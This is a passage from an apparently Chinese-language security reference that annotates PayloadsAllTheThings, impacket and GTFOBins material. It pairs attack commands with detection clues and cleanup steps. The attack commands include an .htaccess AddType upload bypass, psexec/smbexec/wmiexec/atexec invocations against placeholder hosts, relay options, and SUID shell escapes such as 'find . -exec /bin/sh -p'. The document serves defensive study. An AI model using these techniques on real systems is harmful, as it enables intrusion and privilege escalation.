The `AddType` directive in an `.htaccess` file is used to specify the MIME (Multipurpose Internet Mail Extensions) type for different file extensions on an Apache HTTP Server. ...
Here is the basic syntax of the AddType directive:
```

```ps1
AddType mime-type extension [extension ...]
```

```markdown
Exploit `AddType` directive by uploading an .htaccess file with the following content.
```

```ps1
AddType application/x-httpd-php .rce
```

```markdown
Then upload any file with `.rce` extension.
```

**本库注释版：逐行解释**

```apache
# 文件：目标 Web 目录下的 .htaccess（上游第 273–277 行；本库加了注释）
AddType application/x-httpd-php .rce
# AddType                     : Apache 的 mod_mime 指令，把扩展名映射到一个 MIME 类型（第 265–271 行）。
# application/x-httpd-php    : Apache 交给 PHP 处理器（mod_php 或对应 handler）处理的类型。
# .rce                        : 攻击者自选的扩展名；此后上传以 .rce 结尾的文件会被当作 PHP 执行（第 279 行）。
# 前提：该目录允许 .htaccess 覆盖（AllowOverride 覆盖 FileInfo/Options），且文件落在 Apache 提供服务的目录中并可被访问。
# 预期行为：绕过“只允许图片”等上传白名单——先用无害扩展名配置解释规则，再上传任意内容的脚本文件。
```

```text
# 上游第 283–303 行：uwsgi.ini 中 @(filename) 一类“magic”变量，例如 @(exec://...) 读取进程标准输出、@(http://...) 读远程资源；
# 配置文件在 uWSGI 重启、崩溃或自动重载时被解析（第 303 行），可导致命令执行或任意文件读。
# 上游第 305–325 行：覆盖 package.json / composer.json 的 scripts（如 prepare、pre-command-run），在依赖安装/构建时触发命令。
# 上游第 327–350 行：向 site-packages 写 .pth 文件；CPython 的 site 模块在解释器启动时执行 .pth 中的可执行行（第 329–333 行）。
#   第 346–350 行给出了一条写入 persistence.pth、在 Python 启动时回连 10.10.10.10:4242 的示例；
#   本库不复述该命令，只记录检测面：任何 Python 进程启动时的异常外连与 site-packages 下新增 .pth。
# 上游第 205–246 行：PDF 的 /URI、/OpenAction、/GoToR 动作在服务端转换/缩略图/解析时触发外连或文件访问；
#   第 356–403、405–427 行：ImageMagick 与 FFmpeg 的历史漏洞利用示例，是否受影响取决于软件版本与策略配置（如 ImageMagick policy.xml）。
```

**检测线索**（本库补写）

- 文件系统/完整性：Web 根目录或其子目录新出现 `.htaccess`、`web.config`、`uwsgi.ini`、`.user.ini`、`__init__.py`，以及 `package.json`/`composer.json`/`.pth` 被修改；可叠加 Sysmon 11（FileCreate）或文件完整性监控。
- Web 日志：在配置类上传后紧接着请求同目录下非常见扩展名（`.rce`、`.pht`、`.phar`、`.phtml`、`.inc`、`.asa` 等）的文件，并返回 200；同一会话先 PUT/POST 上传配置文件再上传脚本文件，是明显的行为序列。
- 进程与外连：Web 进程派生 shell 或系统命令；ImageMagick/FFmpeg 进程派生 shell 或读取非预期文件；Python 启动即出现到陌生地址的连接。使用 [Sysmon 日志采集](../../../检测响应/Sysmon日志采集/README.md)、[Linux 审计日志](../../../Linux/审计日志/README.md) 与 [Zeek 日志](../../../网络流量/Zeek日志/README.md)。
- 漏洞类：核对 ImageMagick、FFmpeg 版本与策略；ImageTragick 与 CVE-2022-44268 属已修复漏洞，本库未验证上游示例对任何当前版本有效。Web 侧规则可参考 [WAF 与 CRS](../../../Web安全/WAF与CRS/README.md) 与 [文件上传](../../../Web安全/文件上传/README.md)、[路径与文件包含](../../../Web安全/路径与文件包含/README.md)。

**清理步骤**：删除上传目录中的配置文件、脚本文件与可疑图片/文档；按镜像或已知良好备份重建被修改的 Web 目录与 `site-packages`；轮换应用与数据库凭据；检查 Web 日志定位上传时间与来源，并回看该时间窗内的进程创建、定时任务与账号变更；升级 ImageMagick/FFmpeg 或收紧策略。

**原文入口**：[Upload Insecure Files/README.md](PayloadsAllTheThings/Upload%20Insecure%20Files/README.md)。

---

## 4. impacket：横向执行、枚举与中继

`impacket/README.md` 第 53–63 行列出的版本信息为：最新发布 `Impacket v0.13.1`（第 55 行）、开发版 `Impacket v0.14.0-dev`（第 63 行）；第 110 行说明许可为修改版 Apache。归档的 17 个示例脚本位于 `impacket/examples/`：`GetNPUsers.py`、`GetUserSPNs.py`、`secretsdump.py`、`getTGT.py`、`ticketer.py`、`dacledit.py`、`rbcd.py`、`dpapi.py`、`psexec.py`、`smbexec.py`、`wmiexec.py`、`atexec.py`、`ntlmrelayx.py`、`lookupsid.py`、`samrdump.py`、`mssqlclient.py`、`smbclient.py`。前 8 个的凭据/Kerberos/ACL 用法见 [Windows凭据获取与域内Kerberos工具.md](Windows凭据获取与域内Kerberos工具.md)；本节整理后 9 个。

共同前提（本库整理）：脚本用 Python 3 运行于操作端；`target` 位置参数格式为 `[[domain/]username[:password]@]<targetName or address>`，所有脚本都另支持 `-hashes LMHASH:NTHASH`、`-k`（Kerberos，默认读 `KRB5CCNAME` 指向的 ccache）、`-aesKey`、`-no-pass`、`-dc-ip`（多数还有 `-target-ip`、`-port`、`-ts`、`-debug`、`-codec`）。远程执行类脚本需要目标账户具备管理员权限，且目标 445/139 端口可达；本库未运行这些脚本。

### 4.1 `psexec.py`（671 行）

**上游原文：参数定义（第 590–596、626–629 行）**

```python
    parser.add_argument('target', action='store', help='[[domain/]username[:password]@]<targetName or address>')
    parser.add_argument('command', nargs='*', default = ' ', help='command (or arguments if -c is used) to execute at the target (w/o path) - (default:cmd.exe)')
    parser.add_argument('-c', action='store',metavar = "pathname",  help='copy the filename for later execution, arguments are passed in the command option')
    parser.add_argument('-path', action='store', help='path of the command to execute')
    parser.add_argument('-file', action='store', help="alternative RemCom binary (be sure it doesn't require CRT)")
```

```python
    group.add_argument('-service-name', action='store', metavar="service_name", default = '', help='The name of the service used to trigger the payload')
    group.add_argument('-remote-binary-name', action='store', metavar="remote_binary_name", default = None, help='This will be the name of the executable uploaded on the target')
```

**本库注释版：调用与步骤**（示例，未执行）

```bash
# 本库注释版：占位域 LAB、占位账户与口令、占位目标 10.0.0.10 均为虚构，未在任何环境执行。
python3 psexec.py 'LAB/Administrator:PlaceholderPass@10.0.0.10' 'whoami' \
    -service-name LabSvc01 -remote-binary-name lab_svc.exe
# target                      : 第 590 行；也可写 -hashes LMHASH:NTHASH 做传递哈希、-k 用 Kerberos 票据（第 607–614 行）。
# 'whoami'                    : 位置参数 command，默认值为 cmd.exe；脚本通过 RemCom 服务端执行它（第 591–592 行）。
# -service-name LabSvc01      : 安装到目标的服务名（第 626 行）；不指定时由 impacket 的 serviceinstall 模块生成。
# -remote-binary-name lab_svc.exe : 上传到目标的服务二进制文件名（第 628–629 行）；不指定时取默认随机名。
# -c <本地文件>               : 先把本地文件复制到目标，再把文件名作为 command 传入执行（第 593 行）；执行后被删除（第 205–207 行）。
# -file <本地文件>             : 用自备的替代 RemCom 二进制（第 596 行）；默认使用 impacket 内置的 remcomsvc.RemComSvc()（第 142–143 行）。
# 执行流程（第 142–204 行）：ServiceInstall 上传并注册服务 → 启动服务 → 经 RemCom 命名管道
#   （RemCom_communicaton 及 RemCom_stdin/stdout/stderr，第 165、185–193 行）收发命令与输出 → 结束后 installService.uninstall()
#   卸载服务（第 204 行；异常路径第 218–221 行也会尝试卸载）。
```

**预期行为**：目标上临时出现一个由 `services.exe` 启动的服务进程，该进程通过命名管道把命令的 stdout/stderr 回传给操作端；命令结束后脚本尝试删除服务与上传的二进制。若脚本中途被强杀，服务和文件可能残留。

**检测线索**（本库补写）：安全日志 7045（服务安装），`ImagePath` 指向 `%SystemRoot%`（ADMIN$ 上传位置）下的随机名或 `-remote-binary-name` 指定的可执行文件；4697（若启用“审核安全系统扩展”）；SYSTEM 权限的 `cmd.exe`/目标命令由 `services.exe` 派生（4688/Sysmon 1 父进程 `services.exe`）；ADMIN$ 写入（5140/5145，若启用详细共享审计）与 Sysmon 11 在 `C:\Windows` 下创建 exe；4624 类型 3 的网络登录。Sigma 规则思路见 [Sigma 规则](../../../检测响应/Sigma规则/README.md)，审计来源见 [Windows 审计证据](../../../检测响应/Windows审计证据/README.md)。

**清理步骤**：正常情况下 `uninstall()` 已删除服务与文件；仍应在目标上核对 `sc.exe query` 是否残留 `-service-name` 指定的服务，检查 `C:\Windows` 下是否存在 `-remote-binary-name` 或随机名 exe/RemCom 文件并删除；删除 `-c` 复制到目标或共享目录的文件；导出 7045/4688/Sysmon 日志后回滚快照。

**原文入口**：[impacket/examples/psexec.py](impacket/examples/psexec.py)。

### 4.2 `smbexec.py`（404 行）

**上游原文：参数定义（第 322–326、334–335、346–347 行）**

```python
    parser.add_argument('target', action='store', help='[[domain/]username[:password]@]<targetName or address>')
    parser.add_argument('-share', action='store', default = 'C$', help='share where the output will be grabbed from (default C$)')
    parser.add_argument('-mode', action='store', choices = {'SERVER','SHARE'}, default='SHARE',
                        help='mode to use (default SHARE, SERVER needs root!)')
```

```python
    parser.add_argument('-shell-type', action='store', default = 'cmd', choices = ['cmd', 'powershell'], help='choose a command processor for the semi-interactive shell')
```

```python
    group.add_argument('-service-name', action='store', metavar="service_name", help='The name of the service used to trigger the payload')
```

**本库注释版：调用与步骤**（示例，未执行）

```bash
# 本库注释版：占位账户与目标，未执行。
python3 smbexec.py 'LAB/Administrator:PlaceholderPass@10.0.0.10' -share C$ -shell-type cmd -service-name LabSvc02
# target          : 第 322 行；认证参数同上（-hashes/-k/-aesKey 等，第 351–358 行）。
# -share C$       : 输出文件所在的共享，默认 C$（第 323–324 行）；该共享根对应目标 C:\。
# -mode SHARE     : 默认 SHARE 模式经指定共享读写；SERVER 模式在操作端起本地 SMB 服务接收输出，需要 root（第 325–326 行）。
# -shell-type cmd : 半交互 shell 的命令处理器，可选 cmd 或 powershell（第 334–335 行）；powershell 时命令先做 UTF-16LE base64（第 278–280 行）。
# -service-name   : 服务名（第 346 行）；不指定时随机取 8 个字母（第 136–137 行）。
# 执行机制（据源码整理）：
#   输出文件名固定为 __output_ 加 8 个随机字母（第 57 行），路径 \\%COMPUTERNAME%\<share>\__output_xxxx（第 178 行）。
#   每条命令动态创建服务，lpBinaryPathName 形如：
#     %COMSPEC% /Q /c echo <命令> ^> \\%COMPUTERNAME%\C$\__output_xxxx 2^>^&1 > %SYSTEMROOT%\<随机8字母>.bat & %COMSPEC% /Q /c <该bat>（第 181–182、282–293 行）
#   启动服务后立即 hRDeleteService（第 300 行），随后从共享读取输出文件（第 302 行）。
#   退出时 finish() 删除输出文件并再次尝试删除服务（第 209–229 行）。
```

**预期行为**：每输入一条命令，目标上出现一次“创建服务 → 启动 → 立即标记删除”的序列，输出写入共享根目录的 `__output_<8 位随机>` 文件，由脚本读回并删除；`%SYSTEMROOT%` 下会短暂出现随机名 `.bat` 文件（命令末尾 `del` 删除，第 289 行）。非交互命令可通过管道传入。

**检测线索**（本库补写）：7045 中服务 `ImagePath` 不以盘符或可执行文件开头，而是 `%COMSPEC% /Q /c echo ... \\%COMPUTERNAME%\C$\__output_...` 形式，且每条命令一次；`services.exe` 派生 `cmd.exe`（4688/Sysmon 1）；共享根目录新建 `__output_*` 文件（Sysmon 11 可见 `C:\__output_*`）、`C:\Windows\*.bat` 短暂创建；4720/7045 等按实际审核策略；IPC$/C$ 网络访问对应 4624 类型 3 与 5140/5145。由于服务名随机且每条命令重建，按服务名关联会漏；应按 ImagePath 模板、父进程与文件路径关联。

**清理步骤**：脚本退出时已删除输出文件并尝试删除服务；仍应检查 `C:\__output_*`、`C:\Windows` 下随机名 `.bat` 与残留服务（`sc.exe query` 对照 `-service-name` 或按 ImagePath 特征排查）；导出 7045、4688、Sysmon 11 与共享访问日志；回滚实验机。

**原文入口**：[impacket/examples/smbexec.py](impacket/examples/smbexec.py)。

### 4.3 `wmiexec.py`（469 行）

**上游原文：参数定义（第 360–378 行，节选）**

```python
    parser.add_argument('target', action='store', help='[[domain/]username[:password]@]<targetName or address>')
    parser.add_argument('-share', action='store', default='ADMIN$', help='share where the output will be grabbed from (default ADMIN$)')
    parser.add_argument('-nooutput', action='store_true', default=False, help='whether or not to print the output (and make the command run silently)')
    parser.add_argument('-ts', action='store_true', help='Adds timestamp to every logging output')
    parser.add_argument('-silentcommand', action='store_true', default=False,
                        help='does not execute cmd.exe to run given command (no output) instead')
    parser.add_argument('-shell-type', action='store', default='cmd', choices=['cmd', 'powershell'],
                        help='choose a command processor for the semi-interactive shell')
    parser.add_argument('command', nargs='*', default=' ', help='command to execute at the target. If empty it will launch a semi-interactive shell')
```

**本库注释版：调用与步骤**（示例，未执行）

```bash
# 本库注释版：占位账户与目标，未执行。
python3 wmiexec.py 'LAB/Administrator:PlaceholderPass@10.0.0.10' -share ADMIN$ 'whoami'
# target            : 第 360 行；-hashes/-k/-aesKey 等认证参数见第 383–398 行。
# -share ADMIN$     : 输出文件读取共享，默认 ADMIN$（第 361 行），对应目标 C:\Windows。
# 'whoami'          : 单条命令；不写则进入半交互 shell（第 378 行）。
# -shell-type       : cmd 或 powershell（第 374 行）；powershell 时命令以 -EncodedCommand 形式提交。
# -silentcommand    : 不经 cmd.exe，直接 Create 给定命令行且不取输出（第 366–367、144–146 行）。
# 执行机制（据源码整理）：经由 WMI 取得 Win32_Process（第 98 行），把命令拼成
#   cmd.exe /Q /c <命令> 1> \\127.0.0.1\ADMIN$\__<timestamp> 2>&1（第 45、125–127、292 行），
#   调用 Win32_Process.Create(command, cwd, None)（第 293 行）；再从共享读取输出文件并在处理后 deleteFile（第 282 行）。
```

**预期行为**：目标上不创建服务、不落 exe；每次命令由 WMI 提供程序派生 `cmd.exe`（或 `-silentcommand` 指定的进程），输出经本机回环 SMB 写入 `C:\Windows\__<timestamp>` 文件后被读回删除。生成的文件名带时间戳，每次命令不同。

**检测线索**（本库补写）：4688/Sysmon 1 中 `cmd.exe` 的父进程为 `WmiPrvSE.exe`（或 WMI 相关宿主）；`Microsoft-Windows-WMI-Activity/Operational` 中 Win32_Process 相关提供程序活动（5857/5858 等，具体事件因主机配置而异，需先在实验机确认）；`C:\Windows` 根目录出现 `__<数字时间戳>` 文件（Sysmon 11）；4624 类型 3；无 7045。Sysmon 事件与字段见 [Sysmon 日志采集](../../../检测响应/Sysmon日志采集/README.md)，WMI 持久化的相邻检测见 [内存驻留与进程注入及持久化.md](内存驻留与进程注入及持久化.md) 第 2.2 节。

**清理步骤**：结束由 WmiPrvSE 派生的命令进程；删除 `C:\Windows\__<timestamp>` 输出文件；无需删除服务；核对 WMI 仓库没有被写入永久订阅（对比 Sysmon 19–21，排除被借 WMI 做持久化）；导出日志并回滚。

**原文入口**：[impacket/examples/wmiexec.py](impacket/examples/wmiexec.py)。

### 4.4 `atexec.py`（338 行）

**上游原文：参数定义（第 264–268、286–295 行，节选）**

```python
    parser.add_argument('target', action='store', help='[[domain/]username[:password]@]<targetName or address>')
    parser.add_argument('command', action='store', nargs='*', default=' ', help='command to execute at the target ')
    parser.add_argument('-session-id', action='store', type=int, help='an existed logon session to use (no output, no cmd.exe)')
    parser.add_argument('-ts', action='store_true', help='adds timestamp to every logging output')
    parser.add_argument('-silentcommand', action='store_true', default = False, help='does not execute cmd.exe to run given command')
```

**本库注释版：调用与步骤**（示例，未执行）

```bash
# 本库注释版：占位账户与目标，未执行。
python3 atexec.py 'LAB/Administrator:PlaceholderPass@10.0.0.10' 'whoami' -silentcommand
# target           : 第 264 行；认证参数见第 286–295 行（-hashes/-k/-aesKey/-dc-ip/-keytab）。
# 'whoami'         : 要执行的命令（第 265 行）。
# -silentcommand   : 不经 cmd.exe 包装直接提交命令（第 268 行）；-session-id 则复用已有登录会话（第 266 行）。
# 执行机制（据源码整理）：通过 \pipe\atsvc 的 ATSVC RPC 接口注册一次性任务（第 65 行），
#   任务命令形如 cmd /C <命令> > %windir%\Temp\<随机名>.tmp 2>&1（第 125 行）；
#   随后从 ADMIN$ 的 Temp\<随机名>.tmp 读取输出（第 237–238 行）并删除该文件（第 252–253 行）。
```

**预期行为**：任务由 Task Scheduler 服务在目标上运行，通常以 SYSTEM 权限执行；输出通过 `%windir%\Temp` 下的临时文件回传后删除；任务计划本身为一次性触发。命令没有回显路径时（`-silentcommand`、`-session-id`）脚本不读取输出。

**检测线索**（本库补写）：`Microsoft-Windows-TaskScheduler/Operational` 106（任务已注册）与 200/201（动作启动/完成），任务动作含 `cmd /C ... > %windir%\Temp\*.tmp`；安全日志 4698（若启用审核）；4688/Sysmon 1 中 `cmd.exe` 由任务计划宿主（如 `taskeng.exe`/`svchost.exe`）派生；`C:\Windows\Temp\*.tmp` 新建与删除（Sysmon 11）；4624 类型 3、5145 访问 ADMIN$\Temp。计划任务检测可参考 [Sigma 规则](../../../检测响应/Sigma规则/README.md) 与 [Windows 审计证据](../../../检测响应/Windows审计证据/README.md)。

**清理步骤**：脚本会删除临时输出文件，但应另行核对计划任务（目标上 `schtasks /query /fo list /v` 查看来历不明的任务，或 PowerShell `Get-ScheduledTask`）并删除残留项；清理 `C:\Windows\Temp` 下异常 `.tmp`；导出 106/4698/4688 日志；回滚。

**原文入口**：[impacket/examples/atexec.py](impacket/examples/atexec.py)。

### 4.5 `ntlmrelayx.py`（666 行，中继）

**上游原文：参数摘录（第 293、297、301、342、345、345–355 行中与中继目标相关的部分）**

```python
    parser.add_argument('-t',"--target", action='store', metavar = 'TARGET', help="Target to relay the credentials to, can be a HOST, HOST:PORT or DOMAIN/HOST ...")
    parser.add_argument('-tf', action='store', metavar = 'TARGETSFILE', help='File that contains targets by hostname or IP address, one per line. ...')
    parser.add_argument('-w', action='store_true', help='Watch the target file for changes and update target list automatically')
    parser.add_argument('-i','--interactive', action='store_true',help='Launch an smbclient, LDAP console or SQL shell instead ...')
```

```python
    parser.add_argument('-smb2support', action="store_true", default=False, help='SMB2 Support')
```

```python
    parser.add_argument('-socks', action='store_true', default=False, help='Launch a SOCKS proxy server that will be used to relay the connections ...')
```

**本库注释版：参数含义**（未执行；只列意义，不给完整中继命令）

```text
-t TARGET / -tf FILE / -w : 指定中继目标（单个或文件，一行一个），-w 在文件变化时热更新目标列表（第 293–300 行）。
-smb2support              : 启用 SMB2 支持（第 342 行）；不启用时对仅支持 SMB2/3 的主机中继会失败。
-socks                    : 成功中继后保持会话并提供本地 SOCKS 代理（默认监听 127.0.0.1:1080，可用 -socks-address/-socks-port 修改，第 345–348 行），
                            便于后续手工使用被中继的会话。
-i / --interactive        : 中继成功后直接进入 smbclient / LDAP 控制台 / SQL shell（第 301 行）。
--adcs、--template、--altname : AD CS 中继攻击选项（第 448–452 行），属证书相关，见凭据文档。
--shadow-credentials、--delegate-access、--escalate-user、--dump-laps 等 : LDAP/SMB 中继后的写入类动作（第 417–430、460–470 行）。
前提（本库整理）：目标主机未强制 SMB 签名（SMB 中继）或 LDAP 通道未启用签名/通道绑定；需要能让受害主机向中继器发起认证
（如被诱导访问 UNC 路径、或由其他工具触发认证）；中继器自身不能同时作为 SMB 客户端去连接发起认证的主机。
```

**预期行为**：攻击端监听 SMB/HTTP/LDAP 等服务，把收到的 NTLM 认证转发到 `-t`/`-tf` 列出的目标；`-socks` 时成功后保留会话；启用对应 LDAP/AD CS 选项时可能在目录中写入属性（如 `msDS-KeyCredentialLink`、ACE、计算机账户）。

**检测线索**（本库补写）：目标侧 4624 类型 3（NTLM 网络登录）来自中继主机而非发起认证的主机，账户为受害机器账户或用户账户；若中继到 SMB 并执行，7045/4688 等随之出现；LDAP 写入对应 5136（目录服务更改）或 4662（对象访问，需 SACL）；AD CS 相关对应 4886/4887（证书请求/颁发）。防御基线：强制 SMB 签名、LDAP 通道绑定与签名、禁用 NTLM 或启用 NTLM 审核（[Windows 安全基线](../../../Windows/安全基线/README.md)、[Active Directory 目录](../../../身份权限/ActiveDirectory目录/README.md)）。

**清理步骤**：停止中继进程 → 用凭据文档中的 `rbcd.py`/`dacledit.py` 等工具核对并撤销被写入的委派/ACL/`msDS-KeyCredentialLink`（相关用法见 [Windows凭据获取与域内Kerberos工具.md](Windows凭据获取与域内Kerberos工具.md)）→ 轮换被中继的账户口令 → 导出 4624/5136/4886/7045 日志 → 回滚。

**原文入口**：[impacket/examples/ntlmrelayx.py](impacket/examples/ntlmrelayx.py)。

### 4.6 `lookupsid.py` 与 `samrdump.py`（账号与 SID 枚举）

**上游原文：`lookupsid.py` 第 156–158、168 行**

```python
    parser.add_argument('target', action='store', help='[[domain/]username[:password]@]<targetName or address>')
    parser.add_argument('maxRid', action='store', default = '4000', nargs='?', help='max Rid to check (default 4000)')
    parser.add_argument('-debug', action='store_true', help='Turn DEBUG output ON')
    parser.add_argument('-ts', action='store_true', help='Adds timestamp to every logging output')
```

**上游原文：`samrdump.py` 第 201–202 行**

```python
    parser.add_argument('target', action='store', help='[[domain/]username[:password]@]<targetName or address>')
    parser.add_argument('-csv', action='store_true', help='Turn CSV output')
```

**本库注释版：调用与说明**（示例，未执行）

```bash
# 本库注释版：占位域与账户，未执行。
python3 lookupsid.py 'LAB/PlaceholderUser:PlaceholderPass@10.0.0.10' 4000 -domain-sids
# 第二个位置参数 maxRid：从 500 起逐 RID 查询直到该值，默认 4000（第 156–157 行）；-domain-sids 同时枚举域 SID（第 168 行）。
# 机制：经 LSARPC 接口查询 LOCAL_SID 映射，逐个 RID 解析为账户名；属于发现类动作（本库整理）。
# 预期输出：本地/域用户与组的 SID 与名称列表，RID 不存在时无结果；不会在目标上创建或修改对象。

python3 samrdump.py 'LAB/PlaceholderUser:PlaceholderPass@10.0.0.10' -csv
# -csv：以逗号分隔输出（第 202 行）；-hashes/-k 等认证参数见第 218–225 行。
# 机制：经 SAMR 接口枚举域用户并打印属性（描述、锁定、口令相关标记等）；属发现类动作（T1087）。
```

**检测线索**（本库补写）：两次操作均为短时只读枚举，不落文件、不改配置；可见面主要是认证与目录访问日志：4624 类型 3，之后再无后续访问；IPC$/命名管道 `lsarpc`、`samr` 被访问，若启用 Sysmon 管道事件（17/18）或对象访问审核可能看到；本机或域用户/组枚举可能生成 4798/4799（“本地用户/组的成员身份被枚举”），域对象读取在配置 SACL 后可能生成 4662。`lookupsid.py` 的连续 RID 探测会产生可观的请求次数，可在网络 IDS/流量元数据中表现为同一来源对目标 135/445 或 RPC 端点的密集短连接（参考 [网络入侵检测](../../../检测响应/网络入侵检测/README.md)）。很多环境默认不开启这些审核，未命中不代表未发生。

**清理步骤**：无持久化改动；将枚举行为纳入事件响应时间线，检查同一来源随后是否出现登录、票据请求或横向执行；轮换被暴露的账户口令；保存认证日志并回滚分析环境。

**原文入口**：[impacket/examples/lookupsid.py](impacket/examples/lookupsid.py)、[impacket/examples/samrdump.py](impacket/examples/samrdump.py)。

### 4.7 `mssqlclient.py` 与 `smbclient.py`（数据库与文件共享客户端）

**上游原文：`mssqlclient.py` 第 37–41、45–46、54–55、75 行**

```python
    parser.add_argument('target', action='store', help='[[domain/]username[:password]@]<targetName or address>')
    parser.add_argument('-db', action='store', help='MSSQL database instance (default None)')
    parser.add_argument('-windows-auth', action='store_true', default=False, help='whether or not to use Windows Authentication. Otherwise it uses SQL Authentication (default)')
    parser.add_argument('-named-pipe', action='store', default=False, help='Connect to the specified SMB named pipe')
    parser.add_argument('-debug', action='store_true', help='Turn DEBUG output ON')
    parser.add_argument('-ts', action='store_true', help='Adds timestamp to every logging output')
    parser.add_argument('-show', action='store_true', help='show the queries')
    parser.add_argument('-command', action='extend', nargs='*', help='Commands to execute in the SQL shell. Multiple commands can be passed.')
    parser.add_argument('-file', type=argparse.FileType('r'), help='input file with commands to execute in the SQL shell')
```

```python
    group.add_argument('-hashes', action="store", metavar = "LMHASH:NTHASH", help='NTLM hashes, format is LMHASH:NTHASH')
    group.add_argument('-auth-smb', action="store", metavar='[domain/]username[:password]', ...)
    group.add_argument('-port', action='store', default='1433', help='target MSSQL port (default 1433)')
```

**上游原文：`smbclient.py` 第 35–39 行**

```python
    parser.add_argument('target', action='store', help='[[domain/]username[:password]@]<targetName or address>')
    parser.add_argument('-inputfile', type=argparse.FileType('r'), help='input file with commands to execute in the mini shell')
    parser.add_argument('-outputfile', action='store', help='Output file to log smbclient actions in')
    parser.add_argument('-debug', action='store_true', help='Turn DEBUG output ON')
    parser.add_argument('-ts', action='store_true', help='Adds timestamp to every logging output')
```

**本库注释版：调用与前提**（示例，未执行）

```bash
# 本库注释版：占位域、账户与目标，未执行。
python3 mssqlclient.py 'LAB/PlaceholderUser:PlaceholderPass@10.0.0.10' -windows-auth -port 1433
# target        : 第 37 行；默认使用 SQL 认证（用户名/口令为 SQL 登录），加 -windows-auth 才用 Windows 认证（第 39 行）。
# -db           : 指定初始数据库（第 38 行）；-port 默认 1433（第 75 行）；-named-pipe 可改走 SMB 命名管道（第 41 行）。
# -command ...  : 非交互执行一条或多条 SQL 命令（第 45 行）；-file 从文件读命令（第 46 行）。
# -hashes / -k / -aesKey : Windows 认证时可配合传递哈希或 Kerberos（第 54–65 行）。
# 前提与边界（本库整理）：能连通目标 1433/TCP 或命名管道；归档的 mssqlclient.py 只负责登录与执行 SQL。
#   是否能由 SQL 进一步执行系统命令取决于该登录在 SQL Server 中的角色与服务器配置（例如 xp_cmdshell 等扩展存储过程是否启用），
#   这些 T-SQL 不在归档脚本内，本库不提供。

# 本库注释版：SMB 迷你 shell
python3 smbclient.py 'LAB/PlaceholderUser:PlaceholderPass@10.0.0.10' -inputfile commands.txt -outputfile smb_session.log
# -inputfile  : 从文件读取要执行的迷你 shell 命令（第 36 行）；-outputfile 记录会话输出（第 37 行）。
# 认证与连接：-hashes / -k / -aesKey（第 43–49 行）、-dc-ip / -target-ip / -port 139|445（第 60–66 行）、-dfs-follow（第 54 行）。
# 用途：列出共享、查看/上传/下载文件、删除文件等 SMB 操作（属远程文件访问与发现）。
```

**检测线索**（本库补写）：

- `mssqlclient.py`：SQL Server 自身日志/错误日志中的登录记录，失败登录错误 18456；Windows 认证时生成 4624 类型 3（来自操作端）；如后续使用 `xp_cmdshell` 等，则 `sqlservr.exe` 派生 `cmd.exe`/`powershell.exe`（4688/Sysmon 1）并可能写文件；若走命名管道，有 SMB 管道连接与 5140/5145（视配置）。
- `smbclient.py`：4624 类型 3；5140/5145（若启用“审核文件共享”详细审计）记录共享访问、读/写/删；Sysmon 11 可看到操作端写入目标共享的文件；大量目录枚举则表现为密集的 SMB 请求。

**清理步骤**：退出客户端会话；删除经 SMB 写入目标的文件；在 SQL Server 核对登录来源与权限，禁用不需要的 `xp_cmdshell` 等扩展过程配置、轮换 SQL 登录口令 → 导出 SQL 日志、4624、4688、5140/5145 日志 → 回滚测试环境。

**原文入口**：[impacket/examples/mssqlclient.py](impacket/examples/mssqlclient.py)、[impacket/examples/smbclient.py](impacket/examples/smbclient.py)。

---

## 5. GTFOBins：Linux 本地提权与逃逸条目

归档范围：`GTFOBins/README.md`、`scope.md`、`LICENSE`（GPL-3.0）与 `_gtfobins/` 下 57 个条目（无 `.md` 扩展名，内容为 YAML front matter）。未归档站点模板、数据字典 `site.data.functions` / `site.data.contexts` 与构建脚本。

**上游原文：项目定位（`GTFOBins/README.md` 第 9–11 行）**

```markdown
GTFOBins is a curated list of Unix-like executables that can be used to bypass local security restrictions in misconfigured systems.

Find the project at: [gtfobins.org](https://gtfobins.org)
```

**上游原文：函数与上下文的关系（`GTFOBins/scope.md` 第 7–15 行）**

```markdown
An executable may support one or more [function](#functions) by providing a number of *examples* for their use, each example may support a number of [contexts](#contexts) that determine the ability of that example to work in that particular condition.
```

**条目结构**（本库整理）：每个条目顶层是 `comment`（可选）与 `functions`；函数名包括 `shell`、`command`、`file-read`、`file-write`、`download`、`upload`、`reverse-shell`、`library-load`、`inherit` 等；每个函数下有若干示例，示例含 `code`、可选的 `comment`、`contexts`、`sender`/`receiver`/`listener`/`tty` 等字段。`contexts` 中的键表示该示例成立的条件：

- `sudo`：当前用户被允许通过 `sudo` 以提权身份运行该程序（例如 sudoers 中授予该二进制）。
- `suid`：该程序带 SUID 位，运行时以文件属主（常为 root）权限执行；部分示例在 `suid` 下给出专门变体（如给 shell 加 `-p`）。
- `capabilities`：给程序赋予 Linux capabilities（如 `CAP_SETUID`）时可用的变体，示例在 `code` 与 `list` 中列出所需能力。
- `unprivileged`：程序本身以普通权限运行即可完成该功能（不涉及提权，只说明该二进制的“合法功能”可以被用来读文件、写文件或回连）。

**上游原文：`_gtfobins/find` 全文（第 1–31 行）**

```yaml
---
functions:
  file-read:
  - code: |-
      find /path/to/input-file -exec cat {} \;
    comment: |-
      This uses `cat` to actually read the file, but since permissions are not dropped, it's executed with the same privileges as `find`.
    contexts:
      sudo:
      suid:
      unprivileged:
  file-write:
  - code: |-
      find / -fprintf /path/to/output-file DATA -quit
    comment: |-
      `DATA` is a format string, it supports some escape sequences.
    contexts:
      sudo:
      suid:
      unprivileged:
  shell:
  - code: |-
      find . -exec /bin/sh \; -quit
    contexts:
      sudo:
      suid:
        code: |-
          find . -exec /bin/sh -p \; -quit
        shell: false
      unprivileged:
...
```

**本库注释版：逐项解释**

```text
find . -exec /bin/sh \; -quit
# find .            : 从当前目录开始遍历；此时 find 进程本身带着 sudo 或 SUID 赋予的权限。
# -exec /bin/sh \;  : 对每个匹配项执行 /bin/sh；`\;` 是 -exec 的结束标记（分号需转义）。
# -quit             : 执行一次后立即退出，不再继续遍历。
# 适用上下文（第 8–11 行）：sudo、suid、unprivileged 三种都列出。suid 时使用下面的 -p 变体（第 26–29 行）。
find . -exec /bin/sh -p \; -quit
# -p : 让 sh 在 euid != uid 时尝试保留 euid，从而在 SUID find 的场景下得到 root shell（GTFOBins suid 专门变体）。

find /path/to/input-file -exec cat {} \;
# file-read 示例：用 find 的权限执行 cat 读取指定文件；GTFOBins 注释说明“实际读文件的是 cat，但权限没有降权，所以与 find 同权限”（第 7 行）。
find / -fprintf /path/to/output-file DATA -quit
# file-write 示例：从根遍历，用 -fprintf 把 DATA（格式串，支持转义序列）写到任意路径并以 find 的权限落地（第 13–20 行）。
```

**上游原文：`_gtfobins/capsh` 全文（第 1–12 行）**

```yaml
---
functions:
  shell:
  - code: |-
      capsh --
